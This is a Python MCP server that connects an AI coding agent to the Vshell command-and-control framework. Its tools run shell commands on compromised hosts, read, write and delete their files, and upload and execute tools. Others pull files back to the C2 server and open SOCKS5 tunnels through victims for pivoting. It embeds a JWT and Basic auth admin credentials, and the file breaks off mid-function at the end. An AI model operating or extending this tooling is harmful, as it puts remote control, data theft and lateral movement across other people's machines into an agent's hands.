# ============================================================
# Vshell MCP Server — 基于 Yakit 抓包逆向的精确实现
#
# 所有 API 请求/响应格式均通过真实 Yakit MITM 流量验证
# VSHELL_URL 默认指向 192.168.80.138:8082（Yakit 实际捕获地址）
#
# 认证方式（两者必须同时发）:
#   Authorization: Basic base64(username:password)
#   Token: <JWT token>
#
# 响应统一格式:
#   {"code":0,"message":"ok","result":...,"type":"success"}
#   code!=0 表示错误
#
# 注册方式（.claude/settings.json）:
#   "mcpServers": {
#     "vshell": {
#       "command": "python",
#       "args": ["-m", "vshell_mcp.server"],
#       "env": {
#         "VSHELL_URL": "http://192.168.80.138:8082",
#         "VSHELL_TOKEN": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ0b2tlbl90eXBlIjoiand0IiwidXNlcl9pZCI6IjEiLCJyb2xlX2lkIjoiMSIsInVzZXJuYW1lIjoiYWRtaW4iLCJleHAiOjE3ODM1Njc5MDQsImlhdCI6MTc4MzUyNDcwNH0.jTYSE_JeNF-UKm07ib5zufPn16k8DwuxNPUaK2fTgBc",
#         "VSHELL_BASICAUTH": "Basic YWRtaW46cXdlMTIzcXdl"
#       }
#     }
#   }
# ============================================================

import asyncio
import base64
import json
import logging
import os
import re
import socket
import subprocess
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Optional

import httpx

_desshell_root = Path(__file__).resolve().parent.parent
if str(_desshell_root) not in sys.path:
    sys.path.insert(0, str(_desshell_root))

from mcp.server.fastmcp import FastMCP

# ============================================================
# Config — 默认值从 Yakit 捕获的实况中提取
# ============================================================

VSHELL_URL = os.environ.get("VSHELL_URL", "http://192.168.80.138:8082")
VSHELL_TOKEN = os.environ.get("VSHELL_TOKEN",
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
    "eyJ0b2tlbl90eXBlIjoiand0IiwidXNlcl9pZCI6IjEiLCJyb2xlX2lkIjoiMSIsInVzZXJuYW1lIjoiYWRtaW4iLCJleHAiOjE3ODM1Njc5MDQsImlhdCI6MTc4MzUyNDcwNH0."
    "jTYSE_JeNF-UKm07ib5zufPn16k8DwuxNPUaK2fTgBc")
VSHELL_BASICAUTH = os.environ.get("VSHELL_BASICAUTH", "Basic YWRtaW46cXdlMTIzcXdl")

# Vshell 要求同时发两个认证头
_HEADERS = {
    "Authorization": VSHELL_BASICAUTH,
    "Token": VSHELL_TOKEN,
    "Content-Type": "application/json;charset=UTF-8",
}

mcp = FastMCP("vshell-c2", log_level="INFO")
logger = logging.getLogger("vshell-mcp")

# ============================================================
# File Deployment Cache — 同一台机器不重复上传
# ============================================================
_deployed_files: dict[tuple[str, str], bool] = {}

def _is_deployed(local_path: str, remote_path: str) -> bool:
    return (os.path.abspath(local_path), remote_path) in _deployed_files

def _mark_deployed(local_path: str, remote_path: str):
    _deployed_files[(os.path.abspath(local_path), remote_path)] = True

# ============================================================
# Tunnel State
# ============================================================
@dataclass
class TunnelState:
    client_id: int
    port: int
    created_at: float

_tunnels: dict[int, TunnelState] = {}

def _reg_tunnel(cid: int, port: int):
    _tunnels[port] = TunnelState(cid, port, time.time())

def _unreg_tunnel(port: int):
    _tunnels.pop(port, None)

def _get_tunnel(port: int) -> Optional[TunnelState]:
    return _tunnels.get(port)

# ============================================================
# HTTP Client — 完全按 Yakit 抓包复现
# ============================================================

async def _post(path: str, body: dict = None, timeout: int = 30) -> dict:
    """向 Vshell 发 POST 请求（带双认证头）。

    按 DevTools 抓包精确复现：
      - 请求体格式：无空格 JSON（与浏览器 JS JSON.stringify 一致）
      - Content-Type: application/json;charset=UTF-8
      - 双认证头：Authorization + Token
    """
    data = json.dumps(body or {}, separators=(",", ":"))  # 无空格，与浏览器一致
    async with httpx.AsyncClient(timeout=timeout) as c:
        r = await c.post(
            f"{VSHELL_URL}{path}",
            headers=_HEADERS,
            content=data,
        )
        r.raise_for_status()
        return r.json()

async def _get(path: str, timeout: int = 30) -> dict:
    """向 Vshell 发 GET 请求（带双认证头）"""
    async with httpx.AsyncClient(timeout=timeout) as c:
        r = await c.get(f"{VSHELL_URL}{path}", headers=_HEADERS)
        r.raise_for_status()
        return r.json()

def _is_ok(resp: dict) -> bool:
    """Vshell 响应格式为 {"code":0,"message":"ok","result":...,"type":"success"}"""
    return resp.get("code") == 0

def _get_msg(resp: dict) -> str:
    return resp.get("message", str(resp))

# ============================================================
# Yakit Proxy Client
# ============================================================
YAKIT_PROXY = os.environ.get("YAKIT_PROXY", "http://127.0.0.1:8081")

def _yakit_available() -> bool:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        r = s.connect_ex(("127.0.0.1", 8081))
        s.close()
        return r == 0
    except Exception:
        return False

# ============================================================
# MCP Tools — Vshell C2
# ============================================================

@mcp.tool()
async def vshell_server_info() -> str:
    """获取 Vshell C2 状态（在线 Agent 数、监听器、版本等）"""
    try:
        info = await _get("/api/dashboard/info")
        if not _is_ok(info):
            return "获取失败: %s" % _get_msg(info)
        r = info.get("result", {})
        lines = [
            "Vshell C2 运行中",
            "  URL: %s" % VSHELL_URL,
            "  版本: %s" % r.get("version", "?"),
            "  在线 Agent: %s" % r.get("clientOnlineCount", 0),
            "  监听器: %d/%d 在线" % (r.get("listenerOnlineCount", 0), r.get("listenerCount", 0)),
            "  SOCKS5 隧道: %s" % r.get("socks5Count", 0),
            "  授权截止: %s" % r.get("licTime", "?"),
        ]
        return "\n".join(lines)
    except Exception as e:
        return "无法连接 %s: %s" % (VSHELL_URL, e)


@mcp.tool()
async def vshell_list_clients(status: str = "true") -> str:
    """列出 Agent 客户端。

    Args:
        status: 筛选状态 ("true"=在线, "false"=离线, ""=全部)
    """
    resp = await _post("/api/client/list", {
        "page": 1, "pageSize": 9999,
        "status": True if status == "true" else (False if status == "false" else ""),
    })
    if not _is_ok(resp):
        return "查询失败: %s" % _get_msg(resp)
    items = resp.get("result", {}).get("items") or []
    if not items:
        total = resp.get("result", {}).get("total", 0)
        online = resp.get("result", {}).get("clientOnlineCount", 0)
        return "没有客户端 (total=%s, online=%s)" % (total, online)

    lines = ["ID | 主机名 | 内网IP | 地址 | 系统 | 在线"]
    lines.append("-" * 80)
    for c in items:
        flag = "+" if c.get("IsConnect") else "-"
        lines.append("  %s %-4s | %-15s | %-15s | %-20s | %-10s" % (
            flag,
            c.get("Id", "?"),
            c.get("HostName", "?")[:15],
            c.get("LocalIP", "?")[:15],
            c.get("Addr", "?")[:20],
            c.get("OsName", "?")[:10],
        ))
    lines.append("总计: %s" % resp.get("result", {}).get("total", 0))
    return "\n".join(lines)


@mcp.tool()
async def vshell_exec_cmd(client_id: int, command: str, timeout: int = 30) -> str:
    """在 Agent 上执行命令（同步，最长 120s）。

    基于 DevTools 抓包逆向格式：
      POST /api/terminal/shell  {"id":"<str>","command":"<cmd>"}
    返回终端完整缓冲区，从中提取命令输出部分。

    假下线自动复查：收到 client is close 后自动试 ID+1，再等 10s 复查。

    Args:
        client_id: Agent ID
        command: 命令
        timeout: 超时秒数
    """
    import asyncio
    import re

    def _extract_output(raw: str, cmd: str) -> str:
        """从终端缓冲区提取命令输出。

        终端格式：
          C:\...>dir
          <输出内容>
          C:\...>

        策略：取最后一个提示符到末尾之间的内容即为输出
        """
        if not raw:
            return "(无输出)"
        # 去除开头可能的大段空白
        raw = raw.strip()
        # 按提示符分割（匹配各种路径提示符如 C:\> C:\Users\xxx>）
        parts = re.split(r'\n[a-zA-Z]:\\.+?>', raw)
        if len(parts) >= 2:
            # 最后一段是命令输出 + 新提示符之间的内容
            out = parts[-1].strip()
            if out:
                return out[:10000]  # 截断防止过大
        # 如果无法按提示符分割，返回原始结果裁剪
        if len(raw) > 10000:
            return raw[-10000:]
        return raw

    async def _try(cid):
        try:
            resp = await _post("/api/terminal/shell",
                {"id": str(cid), "command": command},
                timeout=min(timeout, 120) + 5)
            return resp
        except Exception:
            return None

    resp = await _try(client_id)
    if resp and _is_ok(resp):
        raw = resp.get("result", "")
        return _extract_output(raw, command)

    err = _get_msg(resp) if resp else "connection error"
    # 假下线：收到 close/error 时试 ID+1
    if any(k in err for k in ["close", "error"]):
        c2 = client_id + 1
        resp2 = await _try(c2)
        if resp2 and _is_ok(resp2):
            raw = resp2.get("result", "")
            return "(Agent %d->%d 自动续连)\n%s" % (client_id, c2, _extract_output(raw, command))

        # 等 10s 再试一次
        await asyncio.sleep(10)
        resp3 = await _try(client_id)
        if resp3 and _is_ok(resp3):
            raw = resp3.get("result", "")
            return "(10s复查在线)\n%s" % _extract_output(raw, command)
        resp4 = await _try(c2)
        if resp4 and _is_ok(resp4):
            raw = resp4.get("result", "")
            return "(10s复查 %d->%d)\n%s" % (client_id, c2, _extract_output(raw, command))

        return "Agent %d 不在线 (已试+1、10s复查): %s" % (client_id, err)

    return "执行失败: %s" % err


@mcp.tool()
async def vshell_exec_async(client_id: int, command: str) -> str:
    """在 Agent 上异步执行命令（不等待结果）。

    Args:
        client_id: Agent ID
        command: 命令
    """
    resp = await _post("/api/terminal/exec",
        {"clientId": client_id, "command": command}, timeout=15)
    if resp.get("success"):
        return "命令已异步发送到 Agent %d: %s" % (client_id, command)
    return "发送失败: %s" % (resp.get("message") or str(resp))


# ==================== 文件操作 ====================

@mcp.tool()
async def vshell_get_disks(client_id: int) -> str:
    """列出 Agent 上的磁盘/根目录。

    Args:
        client_id: Agent ID
    """
    resp = await _post("/api/file/getdisk", {"id": client_id}, timeout=15)
    if not _is_ok(resp):
        return "获取失败: %s" % _get_msg(resp)
    items = resp.get("result") or []
    if not items:
        return "(无磁盘信息)"
    lines = ["磁盘列表:", ""]
    for d in items:
        lines.append("  %s (dir=%s, size=%s)" % (
            d.get("name", "?"), d.get("isDir", False), d.get("size", 0)))
    return "\n".join(lines)


@mcp.tool()
async def vshell_list_dir(client_id: int, path: str, page: int = 1, page_size: int = 100, sort_by: str = "time", sort_order: str = "descend") -> str:
    """列出 Agent 上的目录内容。

    基于 DevTools 抓包：浏览器默认按 time+descend 排序。

    Args:
        client_id: Agent ID
        path: 路径（如 "C:/Users" 或 "C:/tmp"）
        page: 页码
        page_size: 每页数量
        sort_by: 排序字段 ("name"/"time"/"size")
        sort_order: 排序方向 ("ascend"/"descend")
    """
    resp = await _post("/api/file/ls", {
        "page": page, "pageSize": page_size,
        "id": client_id, "path": path,
        "field": sort_by, "order": sort_order,
    }, timeout=15)
    if not _is_ok(resp):
        return "列出失败: %s" % _get_msg(resp)
    items = resp.get("result", {}).get("items") or []
    if not items:
        return "目录为空或不存在: %s" % path

    lines = ["%s (%d 项):" % (path, len(items)), ""]
    for f in items:
        ftype = "D" if f.get("isDir") else "F"
        name = f.get("name", "?")
        size = f.get("size", 0)
        mtime = f.get("time", "")
        lines.append("  [%s] %-40s %8s  %s" % (ftype, name, size, mtime))
    return "\n".join(lines)


@mcp.tool()
async def vshell_read_file(client_id: int, path: str, max_bytes: int = 102400) -> str:
    """读取 Agent 上的文件。

    基于 DevTools 抓包逆向格式（注意！不传完整路径，要传目录+文件名）:
      请求: {"id":"86", "path":"C:/", "target":"scan_80.txt"}
      响应: {"code":0, "result": {"content": "base64编码内容"}}

    Args:
        client_id: Agent ID
        path: 路径（如 "C:/scan_80.txt" 或 "C:/Users/..."）
        max_bytes: 最大字节数
    """
    # 自动拆分为 dir + target（Vshell 要求 path=目录, target=文件名）
    import posixpath
    dir_path, filename = posixpath.split(path)
    if not dir_path:
        dir_path = "C:/"
    if not filename:
        return "路径错误，需要完整文件路径: %s" % path

    resp = await _post("/api/file/cat",
        {"id": str(client_id), "path": dir_path, "target": filename}, timeout=30)
    if not _is_ok(resp):
        return "读取失败: %s" % _get_msg(resp)
    content = resp.get("result", {}).get("content", "")
    if not content:
        return "(空文件)"
    try:
        decoded = base64.b64decode(content)
        if len(decoded) > max_bytes:
            preview = decoded[:max_bytes].decode("utf-8", errors="replace")
            return "文件过大 (%d bytes)，前 %d:\n\n%s" % (len(decoded), max_bytes, preview)
        return decoded.decode("utf-8", errors="replace")
    except Exception:
        return "(二进制文件，%d bytes base64)" % len(content)


@mcp.tool()
async def vshell_write_file(client_id: int, path: str, content: str) -> str:
    """写入文件到 Agent。

    基于 DevTools 抓包逆向格式:
      POST /api/file/edit  {"id":"<str>","path":"<file_path>","content":"<text>"}
      响应: {"code":0,"result":null,"type":"success"}

    Args:
        client_id: Agent ID
        path: 远程路径
        content: 文件内容
    """
    resp = await _post("/api/file/edit",
        {"id": str(client_id), "path": path, "content": content}, timeout=30)
    if _is_ok(resp):
        return "文件已写入 Agent %d: %s (%d bytes)" % (client_id, path, len(content.encode()))
    return "写入失败: %s" % _get_msg(resp)


@mcp.tool()
async def vshell_remove_file(client_id: int, path: str) -> str:
    """删除 Agent 上的文件或目录。

    Args:
        client_id: Agent ID
        path: 路径
    """
    resp = await _post("/api/file/rm", {"id": str(client_id), "path": path}, timeout=15)
    if _is_ok(resp):
        return "已删除: %s" % path
    return "删除失败: %s" % _get_msg(resp)


# ==================== 文件上传 ====================

@mcp.tool()
async def vshell_upload_file(
    client_id: int,
    local_path: str,
    remote_path: str = "",
) -> str:
    """上传本地文件到 Agent（multipart 方式）。

    基于 DevTools 抓包完全复现：
      POST /api/file/upload (multipart/form-data)
      Fields: id, path（含文件名完整路径）, file（二进制）
      Headers: ignoreCancelToken: true
      响应: {"code":0,"message":"success","url":"C:/path/to/file"}

    Args:
        client_id: Agent ID
        local_path: 本地路径
        remote_path: 远程保存路径（留空=文件名放 C:/）
    """
    path = Path(local_path)
    if not path.exists():
        return "文件不存在: %s" % local_path
    fname = path.name

    ua_headers = dict(_HEADERS)
    ua_headers.pop("Content-Type", None)  # multipart 自己设 boundary
    ua_headers["ignoreCancelToken"] = "true"

    async with httpx.AsyncClient(timeout=120) as c:
        files = {"file": (fname, path.read_bytes(), "application/octet-stream")}
        r = await c.post(
            "%s/api/file/upload" % VSHELL_URL,
            headers=ua_headers,
            files=files,
            data={"id": str(client_id), "path": remote_path or fname},
        )
        resp = r.json()

    if _is_ok(resp):
        url = resp.get("url", remote_path or fname)
        return "上传成功: %s -> %s" % (local_path, url)
    return "上传失败: %s" % _get_msg(resp)


@mcp.tool()
async def vshell_download_from_agent(
    client_id: int,
    remote_path: str,
    timeout: int = 30,
) -> str:
    """从 Agent 下载文件到 C2 服务器（异步任务，自动轮询进度）。

    基于 DevTools 抓包逆向的两步流程:
      Step 1: POST /api/file/downloadtoserver  → 触发下载
      Step 2: 轮询 POST /api/file/getdownloadper → 等 pre=100

    Args:
        client_id: Agent ID
        remote_path: Agent 上的文件路径（如 "C:/downloads/tcp.exe"）
        timeout: 等下载完成的最大秒数
    """
    import posixpath

    dir_path, filename = posixpath.split(remote_path)
    if not dir_path:
        dir_path = "C:/"
    if not filename:
        return "路径错误，需要完整文件路径: %s" % remote_path

    # 获取文件大小（用于 getdownloadper 参数）
    ls_resp = await _post("/api/file/ls", {
        "page": 1, "pageSize": 100,
        "id": client_id, "path": dir_path,
    }, timeout=10)
    file_size = 0
    if _is_ok(ls_resp):
        for item in (ls_resp.get("result", {}).get("items") or []):
            if item.get("name") == filename:
                file_size = item.get("size", 0)
                break

    # Step 1: 触发下载
    trigger_body = {"id": str(client_id), "path": dir_path, "target": filename}
    trigger = await _post("/api/file/downloadtoserver", trigger_body, timeout=15)
    if not _is_ok(trigger):
        return "触发下载失败: %s" % _get_msg(trigger)

    # Step 2: 轮询进度
    poll_body = {"id": str(client_id), "path": dir_path, "target": filename, "size": file_size}
    deadline = time.time() + timeout
    last_pre = -1
    while time.time() < deadline:
        await asyncio.sleep(1)
        per = await _post("/api/file/getdownloadper", poll_body, timeout=10)
        if _is_ok(per):
            pre = per.get("result", {}).get("pre", 0)
            if pre != last_pre:
                last_pre = pre
            if pre >= 100:
                return (
                    "下载完成!\n"
                    "  文件: %s\n"
                    "  大小: %d bytes\n"
                    "  Agent: %d" % (remote_path, file_size, client_id)
                )
        else:
            return "查进度失败: %s" % _get_msg(per)

    return "下载超时 (%ds)，进度: %d%%" % (timeout, last_pre)


@mcp.tool()
async def vshell_deploy_tool(
    client_id: int,
    local_path: str = "",
    remote_path: str = "",
    exec_args: str = "",
    wait_result: bool = True,
    force: bool = False,
) -> str:
    """部署工具到 Agent 并执行，自动缓存避免重复上传。

    不传 local_path 时跳过上传，直接执行 remote_path。

    Args:
        client_id: Agent ID
        local_path: 本地文件路径（留空=跳过上传）
        remote_path: 远程保存路径
        exec_args: 执行参数
        wait_result: 是否等待结果
        force: 强制重传
    """
    # 跳过上传模式
    if not local_path:
        if not remote_path:
            return "需要 remote_path 或 local_path"
        cmd = "%s %s" % (remote_path, exec_args) if exec_args else remote_path
        if wait_result:
            result = await vshell_exec_cmd(client_id, cmd, timeout=120)
            return "执行: %s\n%s" % (cmd, result[:8000] if result else "(空)")
        return "跳过执行"

    # 上传模式
    path = Path(local_path)
    if not path.exists():
        return "文件不存在: %s" % local_path

    fname = path.name
    exec_path = remote_path or fname

    if not force and _is_deployed(local_path, exec_path):
        msg = "已部署过，跳过上传: %s" % exec_path
        if wait_result:
            cmd = "%s %s" % (exec_path, exec_args) if exec_args else exec_path
            result = await vshell_exec_cmd(client_id, cmd, timeout=120)
            msg += "\n%s" % (result[:8000] if result else "(空)")
        return msg

    # 上传
    async with httpx.AsyncClient(timeout=120) as c:
        files = {"file": (fname, path.read_bytes())}
        r = await c.post(
            "%s/api/file/upload" % VSHELL_URL,
            headers={"Authorization": _HEADERS["Authorization"], "Token": _HEADERS["Token"]},
            files=files,
            data={"id": str(client_id), "path": exec_path},
        )
        upload_resp = r.json()

    if not _is_ok(upload_resp):
        return "上传失败: %s" % _get_msg(upload_resp)

    _mark_deployed(local_path, exec_path)
    msg = "已部署到 Agent %d: %s" % (client_id, exec_path)

    if wait_result:
        cmd = "%s %s" % (exec_path, exec_args) if exec_args else exec_path
        result = await vshell_exec_cmd(client_id, cmd, timeout=120)
        msg += "\n%s" % (result[:8000] if result else "(空)")

    return msg


# ==================== SOCKS5 隧道 ====================

@mcp.tool()
async def vshell_start_socks5(client_id: int, port: int = 0, force: bool = False) -> str:
    """通过 Agent 建立 SOCKS5 隧道。

    Agent 掉线重连后（新 ID 同机器），用 force=True 复用端口。

    Args:
        client_id: Agent ID
        port: 本地端口（0=自动分配）
        force: 端口被占用时强制重建
    """
    if port == 0:
        port = _find_free_port()

    existing = _get_tunnel(port)
    if existing:
        if not force:
            return "端口 %d 已被占用 (Agent %d)。用 force=True 复用。" % (port, existing.client_id)

    # 创建
    resp = await _post("/api/tunnel/add", {
        "ClientId": client_id, "Mode": "socks5", "Port": port,
    }, timeout=15)
    if not _is_ok(resp):
        return "创建隧道失败: %s" % _get_msg(resp)

    # Vshell tunnel add 返回 {"code":0,"message":"add success","type":"success"}
    # 没有 id 字段，需要通过 tunnel list 获取 id
    # 获取刚创建的隧道 ID
    await asyncio.sleep(0.5)
    list_resp = await _post("/api/tunnel/list", {
        "page": 1, "pageSize": 10, "ClientId": client_id,
    }, timeout=15)
    tunnel_id = None
    if _is_ok(list_resp):
        items = list_resp.get("result", {}).get("items")
        if items:
            for t in items:
                if t.get("Port") == port and t.get("ClientId") == client_id:
                    tunnel_id = t.get("Id")
                    break

    if not tunnel_id:
        return "隧道创建成功但无法获取 ID，请手动检查"

    # 启动
    start_resp = await _post("/api/tunnel/start", {"id": tunnel_id}, timeout=15)
    if not _is_ok(start_resp):
        return "启动失败: %s" % _get_msg(start_resp)

    _reg_tunnel(client_id, port)
    return (
        "SOCKS5 隧道已建立\n"
        "  Agent: %d\n"
        "  端口: %d\n"
        "  使用: curl --socks5 127.0.0.1:%d http://target\n"
        "  停止: vshell_stop_socks5(port=%d)" % (
            client_id, port, port, port)
    )


@mcp.tool()
async def vshell_stop_socks5(port: int) -> str:
    """停止 SOCKS5 隧道。

    Args:
        port: 隧道端口
    """
    state = _get_tunnel(port)
    if not state:
        return "端口 %d 无活跃隧道" % port

    # 从 Vshell tunnel list 找到 tunnel ID
    list_resp = await _post("/api/tunnel/list", {
        "page": 1, "pageSize": 10, "ClientId": state.client_id,
    }, timeout=15)
    tunnel_id = None
    if _is_ok(list_resp):
        items = list_resp.get("result", {}).get("items")
        if items:
            for t in items:
                if t.get("Port") == port:
                    tunnel_id = t.get("Id")
                    break

    if tunnel_id:
        await _post("/api/tunnel/stop", {"id": tunnel_id}, timeout=15)
        await _post("/api/tunnel/del", {"id": tunnel_id}, timeout=15)

    _unreg_tunnel(port)
    return "SOCKS5 隧道已停止 (端口 %d, Agent %d)" % (port, state.client_id)


@mcp.tool()
async def vshell_list_tunnels() -> str:
    """列出 Vshell 上的所有 SOCKS5 隧道。"""
    resp = await _post("/api/tunnel/list", {"page": 1, "pageSize": 50, "ClientId": 0}, timeout=15)
    items = resp.get("result", {}).get("items") or []
    if not items:
        return "没有隧道"

    lines = ["ID | Agent | 端口 | 模式 | 状态"]
    lines.append("-" * 50)
    for t in items:
        flag = "+" if t.get("RunStatus") else "-"
        lines.append("  %s %-4s | %-5s | %-5s | %-6s | %s" % (
            flag, t.get("Id"), t.get("ClientId"),
            t.get("Port"), t.get("Mode"), t.get("Remark", "")))
    return "\n".join(lines)


@mcp.tool()
async def vshell_tunnel_curl(
    port: int, url: str, method: str = "GET",
    headers: str = "", data: str = "", timeout: int = 30,
) -> str:
    """通过 SOCKS5 隧道发 HTTP 请求。

    Args:
        port: 隧道端口
        url: 目标 URL
        method: HTTP 方法
        headers: 请求头，每行 "Key: Value"
        data: 请求体
        timeout: 超时秒数
    """
    state = _get_tunnel(port)
    if not state:
        return "端口 %d 无活跃隧道" % port

    cmd = ["curl", "-s", "-S", "--socks5", "127.0.0.1:%d" % port,
           "-X", method, "--max-time", str(timeout)]
    if headers:
        for line in headers.strip().split("\n"):
            line = line.strip()
            if line and ":" in line:
                cmd.extend(["-H", line])
    if data and method in ("POST", "PUT", "PATCH"):
        cmd.extend(["--data", data])
    cmd.append(url)

    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 5)
        output = result.stdout or result.stderr
        if not output:
            output = "(空)"
        return output[:6000]
    except subprocess.TimeoutExpired:
        return "超时"
    except FileNotFoundError:
        return "curl 未安装"


# ==================== 监听器管理 ====================

@mcp.tool()
async def vshell_list_listeners() -> str:
    """列出所有监听器配置。"""
    resp = await _post("/api/listener/list", {
        "page": 1, "pageSize": 10, "ListenerId": 0,
    }, timeout=15)
    items = resp.get("result", {}).get("items") or []
    if not items:
        total = resp.get("result", {}).get("total", 0)
        return "没有监听器 (total=%s)" % total

    lines = ["ID | 模式 | 监听地址 | 连接地址 | 状态"]
    lines.append("-" * 80)
    for l in items:
        flag = "+" if l.get("Status") else "-"
        lines.append("  %s %-4s | %-5s | %-18s | %-25s | %s" % (
            flag, l.get("Id"), l.get("Mode", ""),
            l.get("ListenAddr", ""), l.get("ConnectAddr", ""),
            l.get("Remark", "")))
    return "\n".join(lines)


# ==================== Runner 管理 ====================

@mcp.tool()
async def vshell_list_runners() -> str:
    """列出 Vshell 内置工具（可下发到 Agent 的插件）。"""
    resp = await _get("/api/runner/list", timeout=15)
    if not _is_ok(resp):
        return "获取失败: %s" % _get_msg(resp)
    items = resp.get("result") or []
    if not items:
        return "没有可用工具"
    lines = ["ID | 名称"]
    lines.append("-" * 30)
    for r in items:
        lines.append("  %-4s | %s" % (r.get("id"), r.get("name")))
    return "\n".join(lines)


# ============================================================
# HTTP 发包工具（多引擎对比）
# ============================================================

@mcp.tool()
async def vshell_send_http(
    url: str, method: str = "GET",
    headers: str = "", body: str = "",
    engine: str = "direct", timeout: int = 30,
) -> str:
    """通过指定引擎发 HTTP 请求。

    引擎: direct(Python httpx), yakit(Yakit MITM), curl(curl命令)

    Args:
        url: 目标 URL
        method: HTTP 方法
        headers: 请求头，每行 "Key: Value"
        body: 请求体
        engine: 发包引擎
        timeout: 超时秒数
    """
    hdrs = _parse_headers(headers)

    if engine == "direct":
        try:
            t0 = time.time()
            async with httpx.AsyncClient(timeout=timeout, verify=False) as c:
                r = await c.request(method, url, headers=hdrs, content=body or None)
            elapsed = time.time() - t0
            return (
                "direct: %s %s\n"
                "  状态码: %s\n"
                "  耗时: %.2fs\n"
                "  响应体: %d bytes\n"
                "  ---\n%s" % (
                    method, url, r.status_code, elapsed,
                    len(r.content), r.text[:2000])
            )
        except Exception as e:
            return "direct 错误: %s" % e

    elif engine == "yakit":
        if not _yakit_available():
            return "Yakit 代理未运行 (%s)" % YAKIT_PROXY
        try:
            t0 = time.time()
            async with httpx.AsyncClient(proxy=YAKIT_PROXY, timeout=timeout, verify=False) as c:
                r = await c.request(method, url, headers=hdrs, content=body or None)
            elapsed = time.time() - t0
            return (
                "yakit: %s %s\n"
                "  状态码: %s\n"
                "  耗时: %.2fs\n"
                "  响应体: %d bytes\n"
                "  ---\n%s" % (
                    method, url, r.status_code, elapsed,
                    len(r.content), r.text[:2000])
            )
        except Exception as e:
            return "yakit 错误: %s" % e

    elif engine == "curl":
        try:
            t0 = time.time()
            cmd = ["curl", "-s", "-S", "-i", "-X", method, "--max-time", str(timeout)]
            for k, v in hdrs.items():
                cmd.extend(["-H", "%s: %s" % (k, v)])
            if body and method in ("POST", "PUT", "PATCH"):
                cmd.extend(["--data", body])
            cmd.append(url)
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 5)
            elapsed = time.time() - t0
            output = result.stdout or result.stderr
            return "curl: %.2fs\n---\n%s" % (elapsed, output[:3000] if output else "(空)")
        except subprocess.TimeoutExpired:
            return "curl 超时"
        except FileNotFoundError:
            return "curl 未安装"

    else:
        return "未知引擎: %s (可选: direct/yakit/curl)" % engine


@mcp.tool()
async def vshell_compare_http(
    url: str, method: str = "GET",
    headers: str = "", body: str = "", timeout: int = 30,
) -> str:
    """多引擎对比发包 — 同时用 direct + yakit + curl 发同一请求，对比差异。

    Args:
        url: 目标 URL
        method: HTTP 方法
        headers: 请求头
        body: 请求体
        timeout: 超时秒数
    """
    hdrs = _parse_headers(headers)

    async def _try_direct():
        try:
            t0 = time.time()
            async with httpx.AsyncClient(timeout=timeout, verify=False) as c:
                r = await c.request(method, url, headers=hdrs, content=body or None)
            return {"name": "direct", "ok": True, "status": r.status_code,
                    "elapsed": round(time.time() - t0, 3), "size": len(r.content),
                    "headers": dict(r.headers), "body": r.text[:200]}
        except Exception as e:
            return {"name": "direct", "ok": False, "error": str(e)}

    async def _try_yakit():
        if not _yakit_available():
            return {"name": "yakit", "ok": False, "error": "不可用"}
        try:
            t0 = time.time()
            async with httpx.AsyncClient(proxy=YAKIT_PROXY, timeout=timeout, verify=False) as c:
                r = await c.request(method, url, headers=hdrs, content=body or None)
            return {"name": "yakit", "ok": True, "status": r.status_code,
                    "elapsed": round(time.time() - t0, 3), "size": len(r.content),
                    "headers": dict(r.headers), "body": r.text[:200]}
        except Exception as e:
            return {"name": "yakit", "ok": False, "error": str(e)}

    async def _try_curl():
        try:
            t0 = time.time()
            cmd = ["curl", "-s", "-S", "-i", "-X", method, "--max-time", str(timeout)]
            for k, v in hdrs.items():
                cmd.extend(["-H", "%s: %s" % (k, v)])
            if body and method in ("POST", "PUT", "PATCH"):
                cmd.extend(["--data", body])
            cmd.append(url)
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 5)
            return {"name": "curl", "ok": True,
                    "elapsed": round(time.time() - t0, 3),
                    "raw": (result.stdout or result.stderr)[:500]}
        except Exception as e:
            return {"name": "curl", "ok": False, "error": str(e)}

    results = await asyncio.gather(_try_direct(), _try_yakit(), _try_curl())

    lines = ["多引擎 HTTP 对比: %s %s" % (method, url)]
    lines.append("-" * 60)
    lines.append("%-10s %-8s %-8s %-10s" % ("引擎", "状态码", "耗时", "大小"))
    lines.append("-" * 40)

    statuses = set()
    for r in results:
        if r.get("ok"):
            lines.append("%-10s %-8s %-8ss %-10d" % (
                r["name"], r.get("status", "?"), r.get("elapsed", 0), r.get("size", 0)))
            statuses.add(r.get("status"))
        else:
            lines.append("%-10s %s" % (r["name"], r.get("error", "?")))

    if len(statuses) > 1:
        lines.append("\n** 状态码不一致: %s **" % statuses)

    # 对比 direct vs yakit 响应头
    d = results[0]
    y = results[1]
    if d.get("ok") and y.get("ok"):
        d_h = d.get("headers", {})
        y_h = y.get("headers", {})
        all_keys = set(list(d_h.keys()) + list(y_h.keys()))
        diffs = [k for k in sorted(all_keys) if d_h.get(k) != y_h.get(k)]
        if diffs:
            lines.append("\n响应头差异 (direct vs yakit):")
            for k in diffs[:10]:
                lines.append("  %s: direct=%s  yakit=%s" % (k, d_h.get(k, "-"), y_h.get(k, "-")))

        if d.get("body") and y.get("body") and d["body"] != y["body"]:
            lines.append("\n** 响应体内容不同 **")

    return "\n".join(lines)


# ============================================================
# 诊断
# ============================================================

@mcp.tool()
async def vshell_diagnose() -> str:
    """诊断 Vshell C2、Yakit 代理、curl 连接状态。"""
    lines = ["诊断报告"]
    lines.append("=" * 40)

    # Vshell
    try:
        info = await _get("/api/dashboard/info", timeout=5)
        if _is_ok(info):
            r = info.get("result", {})
            lines.append("Vshell C2 (%s): 正常" % VSHELL_URL)
            lines.append("  版本: %s" % r.get("version", "?"))
            lines.append("  Agent: %d 在线 / %d 总数" % (
                r.get("clientOnlineCount", 0), r.get("clientCount", 0)))
        else:
            lines.append("Vshell C2: 异常 (%s)" % _get_msg(info))
    except Exception as e:
        lines.append("Vshell C2 (%s): 无法连接 - %s" % (VSHELL_URL, e))

    # Yakit
    if _yakit_available():
        lines.append("Yakit 代理 (%s): 正常" % YAKIT_PROXY)
    else:
        lines.append("Yakit 代理 (%s): 未监听" % YAKIT_PROXY)

    # curl
    try:
        r = subprocess.run(["curl", "--version"], capture_output=True, text=True, timeout=5)
